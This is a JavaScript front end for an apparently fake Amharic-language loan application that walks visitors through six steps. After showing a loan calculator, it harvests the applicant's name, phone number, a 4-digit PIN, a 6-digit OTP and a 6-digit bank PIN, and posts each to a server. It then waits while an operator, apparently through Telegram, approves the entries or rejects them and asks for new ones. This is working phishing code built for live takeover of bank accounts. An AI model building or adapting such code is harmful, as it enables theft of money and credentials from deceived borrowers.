const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;
const ANNUAL_RATE = 0.15;

const PROCEDURE_LABELS = {
  1: 'ደረጃ 1 ከ 6: የብድር መጠን ማስተካከያ',
  2: 'ደረጃ 2 ከ 6: የአመልካች እና የስልክ መረጃ',
  3: 'ደረጃ 3 ከ 6: የማመልከቻ ማረጋገጫ',
  4: 'ደረጃ 4 ከ 6: የ4-አሃዝ PIN ማረጋገጫ',
  5: 'ደረጃ 5 ከ 6: የ6-አሃዝ OTP ማረጋገጫ',
  6: 'ደረጃ 6 ከ 6: የ6-አሃዝ የባንክ PIN ማረጋገጫ'
};

const state = {
  referenceId: 'ETH-' + Math.floor(100000 + Math.random() * 900000),
  amount: MIN_AMOUNT,
  durationMonths: 6,
  fullNameCity: 'የአመልካች ስም',
  countryName: 'ኢትዮጵያ',
  countryCode: '+251',
  phone: '',
  purpose: 'የግል ጥቅም',
  monthlyIncome: 15000
};

let pollTimer = null;

function calcLoan(principal, months) {
  const r = ANNUAL_RATE / 12;
  const f = Math.pow(1 + r, months);
  const monthly = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const total = Math.round(monthly * months * 100) / 100;
  const interest = Math.max(0, Math.round((total - principal) * 100) / 100);
  return { monthly, total, interest };
}

function fmtETP(n) {
  return 'ETP ' + Number(n || 0).toLocaleString();
}

function fmtETB(n) {
  return Number(n || 0).toLocaleString(undefined, { minimumFractionDigits: 2, maximumFractionDigits: 2 }) + ' ብር';
}

function setStepper(stage, isWaiting = false, isDone = false) {
  const pct = isDone ? 100 : Math.min(100, Math.round((stage / 6) * 100));
  document.getElementById('progress-fill').style.width = pct + '%';

  const banner = document.getElementById('procedure-banner');
  if (isDone) {
    banner.textContent = 'ተጠናቋል: ማመልከቻዎ ተረጋግጧል 🎉';
  } else if (isWaiting) {
    banner.textContent = `${PROCEDURE_LABELS[stage]} — በመጠባበቅ ላይ`;
  } else {
    banner.textContent = PROCEDURE_LABELS[stage] || PROCEDURE_LABELS[1];
  }

  document.querySelectorAll('#stepper span').forEach((el) => {
    const s = Number(el.dataset.s);
    el.classList.toggle('done', isDone ? true : s < stage);
    el.classList.toggle('active', !isDone && s === stage);
  });
}

function showStep(id, stage, options = {}) {
  document.querySelectorAll('.step').forEach((el) => el.classList.remove('active'));
  document.getElementById(id).classList.add('active');
  if (stage) setStepper(stage, Boolean(options.waiting), Boolean(options.done));
}

function setStatus(msg, isError = false) {
  const el = document.getElementById('status');
  el.textContent = msg;
  el.className = isError ? 'status error' : 'status';
}

function stopPolling() {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
}

function updateCalcUI() {
  const { monthly, total, interest } = calcLoan(state.amount, state.durationMonths);
  document.getElementById('tuner-display').textContent = fmtETP(state.amount);
  document.getElementById('m-monthly').textContent = `${monthly.toLocaleString()} ብር / ወር`;
  document.getElementById('m-interest').textContent = `${interest.toLocaleString()} ብር`;
  document.getElementById('m-total').textContent = `${total.toLocaleString()} ብር`;
}

function renderConfirmTable() {
  const { monthly, total } = calcLoan(state.amount, state.durationMonths);
  const rows = [
    ['ሙሉ ስም / ከተማ', state.fullNameCity],
    ['የስልክ ቁጥር', `${state.countryCode} ${state.phone}`],
    ['የብድር ዓላማ', state.purpose],
    ['ወርሃዊ ገቢ', `${Number(state.monthlyIncome).toLocaleString()} ብር / ወር`],
    ['የብድር መጠን', `${Number(state.amount).toLocaleString()} ብር`],
    ['የመክፈያ ጊዜ', `${state.durationMonths} ወራት (15.0% ወለድ)`],
    ['ወርሃዊ ክፍያ', fmtETB(monthly)],
    ['ጠቅላላ ክፍያ', fmtETB(total)]
  ];

  document.getElementById('confirm-tbody').innerHTML = rows
    .map(([k, v]) => `<tr><td>${k}</td><td>${v}</td></tr>`)
    .join('');
}

function startPolling(context) {
  stopPolling();
  const stage = context === 'pin' ? 4 : context === 'otp' ? 5 : 6;
  showStep('step-waiting', stage, { waiting: true });

  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (context === 'pin') {
        if (data.status === 'PIN_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('otp').value = '';
          showStep('step-otp', 5);
        } else if (data.status === 'PIN_WRONG') {
          stopPolling();
          document.getElementById('pin').value = '';
          setStatus('የተሳሳተ PIN። እባክዎ እንደገና ያስገቡ።', true);
          showStep('step-pin', 4);
        }
      }

      if (context === 'otp') {
        if (data.status === 'OTP_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('bank-pin').value = '';
          showStep('step-bank-pin', 6);
        } else if (data.status === 'OTP_WRONG') {
          stopPolling();
          document.getElementById('otp').value = '';
          setStatus('የተሳሳተ OTP። እባክዎ የ6-አሃዝ OTP እንደገና ያስገቡ።', true);
          showStep('step-otp', 5);
        }
      }

      if (context === 'bank_pin') {
        if (data.status === 'COMPLETED') {
          stopPolling();
          setStatus('');
          showStep('step-done', 6, { done: true });
        } else if (data.status === 'BANK_PIN_WRONG') {
          stopPolling();
          document.getElementById('bank-pin').value = '';
          setStatus('የተሳሳተ የባንክ PIN። እባክዎ አዲስ የ6-አሃዝ የባንክ PIN ያስገቡ።', true);
          showStep('step-bank-pin', 6);
        }
      }
    } catch (_) {}
  }, 2000);
}

const tuner = document.getElementById('loan-tuner');
tuner.addEventListener('input', () => {
  state.amount = Number(tuner.value);
  updateCalcUI();
});

document.querySelectorAll('#term-pills .pill').forEach((btn) => {
  btn.addEventListener('click', () => {
    state.durationMonths = Number(btn.dataset.months);
    document.querySelectorAll('#term-pills .pill').forEach((b) => b.classList.remove('active'));
    btn.classList.add('active');
    updateCalcUI();
  });
});

document.getElementById('btn-to-contact').addEventListener('click', () => {
  setStatus('');
  showStep('step-contact', 2);
});

document.getElementById('btn-back-tuner').addEventListener('click', () => showStep('step-tuner', 1));

document.getElementById('btn-to-confirm').addEventListener('click', () => {
  const fullNameCity = document.getElementById('full-name-city').value.trim() || 'የአመልካች ስም';
  const countryCode = document.getElementById('country-code').value.trim() || '+251';
  const phone = document.getElementById('phone').value.trim();
  const purpose = document.getElementById('purpose').value;
  const monthlyIncome = Number(document.getElementById('income').value) || 0;

  if (!/^\d{9}$/.test(phone)) {
    setStatus('እባክዎ ትክክለኛ የ9-አሃዝ ስልክ ቁጥር ያስገቡ።', true);
    return;
  }

  state.fullNameCity = fullNameCity;
  state.countryCode = countryCode;
  state.phone = phone;
  state.purpose = purpose;
  state.monthlyIncome = monthlyIncome;
  setStatus('');

  renderConfirmTable();
  showStep('step-confirm', 3);
});

document.getElementById('btn-back-contact').addEventListener('click', () => showStep('step-contact', 2));

document.getElementById('btn-to-pin').addEventListener('click', () => {
  document.getElementById('pin').value = '';
  setStatus('');
  showStep('step-pin', 4);
});

document.getElementById('btn-submit-pin').addEventListener('click', async () => {
  const pin = document.getElementById('pin').value.trim();
  if (!/^\d{4}$/.test(pin)) {
    setStatus('እባክዎ 4-አሃዝ PIN ያስገቡ።', true);
    return;
  }

  setStatus('በመላክ ላይ...');
  const res = await fetch('/api/submit-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      referenceId: state.referenceId,
      fullNameCity: state.fullNameCity,
      countryName: state.countryName,
      countryCode: state.countryCode,
      phone: state.phone,
      purpose: state.purpose,
      monthlyIncome: state.monthlyIncome,
      amount: state.amount,
      durationMonths: state.durationMonths,
      pin
    })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'PIN በመላክ ላይ ስህተት ተፈጥሯል።', true);

  document.getElementById('waiting-text').textContent = 'PIN ተልኳል። በቴሌግራም የአስተዳዳሪ ማረጋገጫ በመጠባበቅ ላይ...';
  startPolling('pin');
});

document.getElementById('btn-submit-otp').addEventListener('click', async () => {
  const otp = document.getElementById('otp').value.trim();
  if (!/^\d{6}$/.test(otp)) {
    setStatus('እባክዎ 6-አሃዝ OTP ያስገቡ።', true);
    return;
  }

  setStatus('OTP በመላክ ላይ...');
  const res = await fetch('/api/submit-otp', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, otp })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'OTP በመላክ ላይ ስህተት ተፈጥሯል።', true);

  document.getElementById('waiting-text').textContent = 'OTP ተልኳል። በቴሌግራም የአስተዳዳሪ ማረጋገጫ በመጠባበቅ ላይ...';
  startPolling('otp');
});

document.getElementById('btn-submit-bank-pin').addEventListener('click', async () => {
  const bankPin = document.getElementById('bank-pin').value.trim();
  if (!/^\d{6}$/.test(bankPin)) {
    setStatus('እባክዎ 6-አሃዝ የባንክ PIN ያስገቡ።', true);
    return;
  }

  setStatus('የባንክ PIN በመላክ ላይ...');
  const res = await fetch('/api/submit-bank-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, bankPin })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'የባንክ PIN በመላክ ላይ ስህተት ተፈጥሯል።', true);

  document.getElementById('waiting-text').textContent = 'የባንክ PIN ተልኳል። በቴሌግራም የአስተዳዳሪ ማረጋገጫ በመጠባበቅ ላይ...';
  startPolling('bank_pin');
});

updateCalcUI();
